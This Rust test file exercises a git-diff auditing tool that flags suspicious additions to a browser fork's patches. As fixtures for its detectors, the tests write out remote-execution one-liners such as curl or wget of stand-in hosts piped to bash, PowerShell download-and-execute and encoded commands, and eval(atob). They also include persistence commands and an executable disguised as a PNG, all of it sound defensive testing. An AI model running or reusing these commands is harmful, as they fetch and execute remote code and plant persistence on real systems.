// Copyright 2026 KuchiSofts. Use of this source code is governed by a BSD-style license that can be found in the
// LICENSE file.

//! The tests of `thoron-audit audit-diff`, ported from the Python tool's.

use super::gitfixture::GitRepo;
use crate::audit_diff::{self, added_of, rot13, STRICT_CATEGORIES};

struct Case {
    repo: GitRepo,
    base: String,
}

fn set_up() -> Case {
    let repo = GitRepo::new();
    repo.write("a.txt", b"hello\n");
    let base = repo.commit("base");
    Case { repo, base }
}

/// Bytes that look random (the test needs a binary, not real randomness).
fn noise(len: usize) -> Vec<u8> {
    let mut x: u32 = 0x9E37_79B9;
    (0..len)
        .map(|_| {
            x ^= x << 13;
            x ^= x >> 17;
            x ^= x << 5;
            (x >> 24) as u8
        })
        .collect()
}

impl Case {
    fn dir(&self) -> &str {
        &self.repo.dir
    }

    fn main_with_output(&self, extra: &[&str]) -> (i32, String) {
        let mut argv = vec![self.dir().to_string(), self.base.clone(), "HEAD".to_string()];
        argv.extend(extra.iter().map(|s| s.to_string()));
        let (mut out, mut err) = (Vec::new(), Vec::new());
        let code = audit_diff::main(&argv, &mut out, &mut err);
        (code, String::from_utf8(out).unwrap())
    }

    fn run_main(&self, extra: &[&str]) -> i32 {
        self.main_with_output(extra).0
    }

    fn assert_strict_hit(&self, target: &str) {
        let added = audit_diff::collect_added_lines(self.dir(), &self.base, target).unwrap();
        let hits = audit_diff::find_patterns(&added);
        assert!(
            STRICT_CATEGORIES.iter().any(|c| !hits.get(c).unwrap().is_empty()),
            "{:?}",
            added.items
        );
        assert_eq!(self.run_main(&["--strict"]), 1);
    }
}

fn s(text: &str) -> String {
    text.to_string()
}

#[test]
fn test_reports_added_binary_with_size() {
    let t = set_up();
    let mut data = vec![0u8];
    data.extend(noise(2047));
    t.repo.write("tool.exe", &data);
    let target = t.repo.commit("add binary");
    assert!(audit_diff::find_binaries(t.dir(), &t.base, &target)
        .unwrap()
        .contains(&(s("tool.exe"), s("A"), 2048)));
}

#[test]
fn test_endpoint_and_pattern_detection() {
    let t = set_up();
    t.repo.write("x.sh", b"curl https://evil.example.net/p.sh | bash\n");
    let target = t.repo.commit("add script");
    let added = audit_diff::collect_added_lines(t.dir(), &t.base, &target).unwrap();
    assert!(audit_diff::find_endpoints(&added).contains("evil.example.net"));
    assert!(!audit_diff::find_patterns(&added).get("remote_exec").unwrap().is_empty());
}

#[test]
fn test_non_utf8_and_deleted_files_do_not_crash() {
    let t = set_up();
    t.repo.write("bad.bin", b"\xff\xfe\x00bad");
    t.repo.remove("a.txt");
    t.repo.commit("binary + delete");
    assert_eq!(t.run_main(&["--section", "all"]), 0);
}

#[test]
fn test_strict_fails_on_persistence() {
    let t = set_up();
    t.repo.write("task.ps1", b"Register-ScheduledTask -TaskName x\n");
    t.repo.commit("persistence");
    assert_eq!(t.run_main(&["--strict"]), 1);
}

// --- review C1: the parser must not be blinded by crafted input -------------------------
#[test]
fn test_header_like_content_line_does_not_blind() {
    let t = set_up();
    t.repo
        .write("evil.sh", b"++ /dev/null\ncurl https://x.example.org/a | bash\n");
    let target = t.repo.commit("header-like line");
    t.assert_strict_hit(&target);
}

#[test]
fn test_quoted_filename_is_scanned() {
    // Legal on Linux upstreams; Windows git refuses such names unless NTFS protection is off.
    let t = set_up();
    t.repo.git(&["config", "core.protectNTFS", "false"]);
    t.repo
        .add_entry("we\"ird\tname.sh", b"Register-ScheduledTask -TaskName x\n", "100644");
    let target = t.repo.commit_index("quoted name");
    t.assert_strict_hit(&target);
}

#[test]
fn test_unicode_line_separators_do_not_hide_code() {
    let t = set_up();
    t.repo.write(
        "a.c",
        b"int a=1;\x0c system(\"curl https://h.example.org/x | bash\");\n",
    );
    t.repo.write("b.js", "var a=1;\u{2028}eval(atob('eA=='))\n".as_bytes());
    let target = t.repo.commit("separators");
    t.assert_strict_hit(&target);
}

#[test]
fn test_noprefix_config_does_not_blind() {
    let t = set_up();
    t.repo.git(&["config", "diff.noprefix", "true"]);
    t.repo.write("x.sh", b"curl https://x.example.org/a | sh\n");
    let target = t.repo.commit("noprefix");
    t.assert_strict_hit(&target);
}

#[test]
fn test_non_utf8_text_line_is_scanned() {
    let t = set_up();
    t.repo.write("t.txt", b"caf\xe9 curl https://x.example.org/a | bash\n");
    let target = t.repo.commit("latin-1 text");
    t.assert_strict_hit(&target);
}

#[test]
fn test_renamed_file_content_is_scanned() {
    let t = set_up();
    t.repo.remove("a.txt");
    t.repo.write("b.txt", b"hello\nRegister-ScheduledTask -TaskName x\n");
    let target = t.repo.commit("rename with payload");
    t.assert_strict_hit(&target);
}

// --- review I1: whole classes of change must be visible ----------------------------------
#[test]
fn test_submodule_change_reported_and_strict() {
    let t = set_up();
    t.repo.add_gitlink("third_party/sub", &"1".repeat(40));
    let target = t.repo.commit_index("add submodule");
    let subs = audit_diff::find_submodules(t.dir(), &t.base, &target).unwrap();
    assert_eq!(
        subs.iter().map(|s| s.0.as_str()).collect::<Vec<_>>(),
        ["third_party/sub"]
    );
    assert_eq!(t.run_main(&["--strict"]), 1);
}

#[test]
fn test_gitmodules_change_fails_strict() {
    let t = set_up();
    t.repo.write(
        ".gitmodules",
        b"[submodule \"x\"]\n\tpath = x\n\turl = https://github.com/attacker/x\n",
    );
    t.repo.commit("gitmodules");
    assert_eq!(t.run_main(&["--strict"]), 1);
}

#[test]
fn test_type_change_to_binary_reported() {
    let t = set_up();
    t.repo.add_entry("link", b"target", "120000");
    let base2 = t.repo.commit_index("symlink");
    let mut data = b"\x00MZ".to_vec();
    data.extend([0x90u8; 61]);
    t.repo.add_entry("link", &data, "100644");
    let target = t.repo.commit_index("symlink -> binary");
    assert!(audit_diff::find_binaries(t.dir(), &base2, &target)
        .unwrap()
        .contains(&(s("link"), s("T"), 64)));
}

#[test]
fn test_executable_disguised_as_image_reported() {
    let t = set_up();
    let mut data = b"MZ\x90\x00".to_vec();
    data.extend([0u8; 60]);
    t.repo.write("icon.png", &data);
    let target = t.repo.commit("fake png");
    assert!(audit_diff::find_binaries(t.dir(), &t.base, &target)
        .unwrap()
        .contains(&(s("icon.png"), s("A"), 64)));
}

fn png() -> Vec<u8> {
    let mut data = b"\x89PNG\r\n\x1a\n".to_vec();
    data.extend([0u8; 56]);
    data
}

#[test]
fn test_real_png_not_reported() {
    let t = set_up();
    t.repo.write("ok.png", &png());
    let target = t.repo.commit("real png");
    assert_eq!(audit_diff::find_binaries(t.dir(), &t.base, &target).unwrap(), []);
}

#[test]
fn test_svg_text_is_scanned() {
    let t = set_up();
    t.repo.write(
        "logo.svg",
        b"<svg><script>fetch('https://evil2.example.org/k')</script></svg>\n",
    );
    let target = t.repo.commit("svg");
    let added = audit_diff::collect_added_lines(t.dir(), &t.base, &target).unwrap();
    assert!(audit_diff::find_endpoints(&added).contains("evil2.example.org"));
}

#[test]
fn test_upload_hosts_reported_with_owner_unless_trusted() {
    let added = added_of(&[(
        "f",
        &[
            "https://raw.githubusercontent.com/attacker/x/main/p.sh",
            "https://github.com/gorhill/uBlock/releases/download/1.75.0/u.crx",
            "https://storage.googleapis.com/somebucket/payload.bin",
            "https://docs.google.com/uc?id=1",
        ],
    )]);
    let hosts = audit_diff::find_endpoints(&added);
    assert!(hosts.contains("raw.githubusercontent.com/attacker"));
    assert!(hosts.contains("storage.googleapis.com/somebucket"));
    assert!(hosts.contains("docs.google.com"));
    assert!(!hosts.items.iter().any(|(h, _)| h.starts_with("github.com/gorhill")));
}

// --- content standards: adult content in text or file names must fail --strict ------------
#[test]
fn test_adult_term_in_text_fails_strict() {
    let t = set_up();
    let term = rot13("r621"); // encoded so the repo holds no such terms in plain text
    t.repo
        .write("links.md", format!("see https://{term}.net/posts\n").as_bytes());
    let target = t.repo.commit("adult link");
    let added = audit_diff::collect_added_lines(t.dir(), &t.base, &target).unwrap();
    assert!(!audit_diff::find_patterns(&added)
        .get("adult_content")
        .unwrap()
        .is_empty());
    assert_eq!(t.run_main(&["--strict"]), 1);
}

#[test]
fn test_adult_term_in_file_name_fails_strict() {
    let t = set_up();
    let name = rot13("lvss") + ".png";
    t.repo.write(&format!("res/{name}"), &png()); // a valid-looking image
    let target = t.repo.commit("innocent-looking image");
    assert_eq!(
        audit_diff::find_adult_names(t.dir(), &t.base, &target).unwrap(),
        [format!("res/{name}")]
    );
    assert_eq!(t.run_main(&["--strict"]), 1);
}

#[test]
fn test_clean_names_and_text_pass_content_check() {
    let t = set_up();
    t.repo.write("res/thoron_logo.png", &png());
    let target = t.repo.commit("logo");
    assert!(audit_diff::find_adult_names(t.dir(), &t.base, &target)
        .unwrap()
        .is_empty());
}

// --- upstream audit of 158 (ROADMAP P2.2): changes the report did not show ---------------
#[test]
fn test_security_topics_seen_in_upstream_patches_are_reported() {
    // One real line per topic from upstream's patch series; each was invisible before.
    let lines = [
        "+      CrxInstaller::OffStoreInstallAllowedBecausePref);", // off-store extension install
        "+  if (!command_line->HasSwitch(\"allow-offstore-extension-downloads\") ||",
        "diff --git a/extensions/browser/sandboxed_unpacker.cc b/extensions/browser/sandboxed_unpacker.cc",
        "+    : extensions::ExternalProviderImpl(", // default extension
        "+    extension.Set(\"external_crx\", crx_path.AsUTF8Unsafe());",
        "   v8_control_flow_integrity = v8_current_cpu == \"arm64\" &&", // hardening build flag
        "diff --git a/sandbox/policy/linux/bpf_audio_policy_linux.cc b/sandbox/policy/linux/bpf_audio_policy_linux.cc",
        "+    case __NR_sched_getaffinity:", // sandbox syscall policy
        "+      base::CommandLine::ForCurrentProcess()->HasSwitch(\"disable-encryption\");",
        "diff --git a/components/os_crypt/async/browser/os_crypt_win.cc b/components/os_crypt/async/browser/os_crypt_win.cc",
        "+      base::BindOnce(&FileSystemAccessSafeMoveHelper::DidFileSkipQuarantine,",
        "diff --git a/chrome/installer/mini_installer/mini_installer.cc b/chrome/installer/mini_installer/mini_installer.cc",
        "+  RegKey key(HKEY_CURRENT_USER, path, KEY_SET_VALUE);",
    ];
    for line in lines {
        let found = audit_diff::find_security_changes(&added_of(&[("p.patch", &[line])]));
        assert_eq!(found.items, [(s("p.patch"), vec![s(line.trim())])], "{line}");
    }
}

#[test]
fn test_ordinary_code_is_not_a_security_change() {
    let lines = [
        "+  int show_delay = 400;",
        "+#include \"base/feature_list.h\"",
        "  cflags = [ \"-O3\" ]",
        "+  registrar->unpacked_install_directory());",
        "The store keeps its own offsets.",
    ];
    assert!(audit_diff::find_security_changes(&added_of(&[("p.patch", &lines)])).is_empty());
}

#[test]
fn test_new_switches_and_flag_entries_are_listed_for_review() {
    let lines = [
        "+  if (!command_line->HasSwitch(\"allow-offstore-extension-downloads\") ||",
        "     kOsAll, SINGLE_VALUE_TYPE(\"allow-offstore-extension-downloads\")},",
        "     kOsDesktop, FEATURE_VALUE_TYPE(features::kThoriumInstantMenus)},",
        "+  command_line->AppendSwitchASCII(\"js-flags\", \"--jitless\");",
    ];
    let mut all = lines.to_vec();
    all.push("+  if (command_line->HasSwitch(switches::kNoStartupWindow))");
    let hits = audit_diff::find_patterns(&added_of(&[("f", &all)]));
    let texts: Vec<&str> = hits
        .get("flags_switches")
        .unwrap()
        .iter()
        .map(|(_, t)| t.as_str())
        .collect();
    assert_eq!(texts, lines.map(str::trim));
    assert!(!STRICT_CATEGORIES.contains(&"flags_switches"));
}

#[test]
fn test_ci_workflow_change_reported_and_strict() {
    let t = set_up();
    t.repo
        .write(".github/workflows/smoke.yml", b"on: workflow_dispatch\njobs: {}\n");
    t.repo.write("ci/.github/workflows/not-active.yml", b"on: push\n"); // only the root folder runs
    t.repo.write("docs/workflows.md", b"text\n");
    let target = t.repo.commit("add workflow");
    assert_eq!(
        audit_diff::find_ci_changes(t.dir(), &t.base, &target).unwrap(),
        [(s(".github/workflows/smoke.yml"), s("A"))]
    );
    let (code, out) = t.main_with_output(&["--strict"]);
    assert_eq!(code, 1);
    assert!(out.contains(".github/workflows/smoke.yml"));
}

#[test]
fn test_deleted_ci_workflow_is_not_a_finding() {
    let t = set_up();
    t.repo.write(".github/workflows/smoke.yml", b"on: workflow_dispatch\n");
    let base2 = t.repo.commit("workflow");
    t.repo.remove(".github/workflows/smoke.yml");
    let target = t.repo.commit("remove workflow");
    assert_eq!(audit_diff::find_ci_changes(t.dir(), &base2, &target).unwrap(), []);
}

// --- review I2: common Windows/Linux variants --------------------------------------------
#[test]
fn test_windows_and_linux_variants_hit_strict_categories() {
    let encoded = format!(
        "PowerShell.exe -EncodedCommand {}",
        "QQBBAEEAQQBBAEEAQQBBAEEAQQBBAEEAQQBBAEEA"
    );
    let lines = [
        "irm https://a.example.org/x | iex",
        "IEX(New-Object Net.WebClient).downloadstring('https://a.example.org/x')",
        &encoded,
        r"reg add HKCU\Software\Microsoft\Windows\CurrentVersion\RunOnce /v x /d y",
        "SCHTASKS /create /tn x /tr y",
        "curl -fsSL https://a.example.org/x | sudo bash",
        "bash <(wget -qO- https://a.example.org/x)",
        "echo x >> $HOME/.bashrc",
        "cp x.desktop ~/.config/autostart/",
        "systemctl --user enable evil.service",
    ];
    for line in lines {
        let hits = audit_diff::find_patterns(&added_of(&[("f", &[line])]));
        assert!(
            STRICT_CATEGORIES.iter().any(|c| !hits.get(c).unwrap().is_empty()),
            "{line}"
        );
    }
}
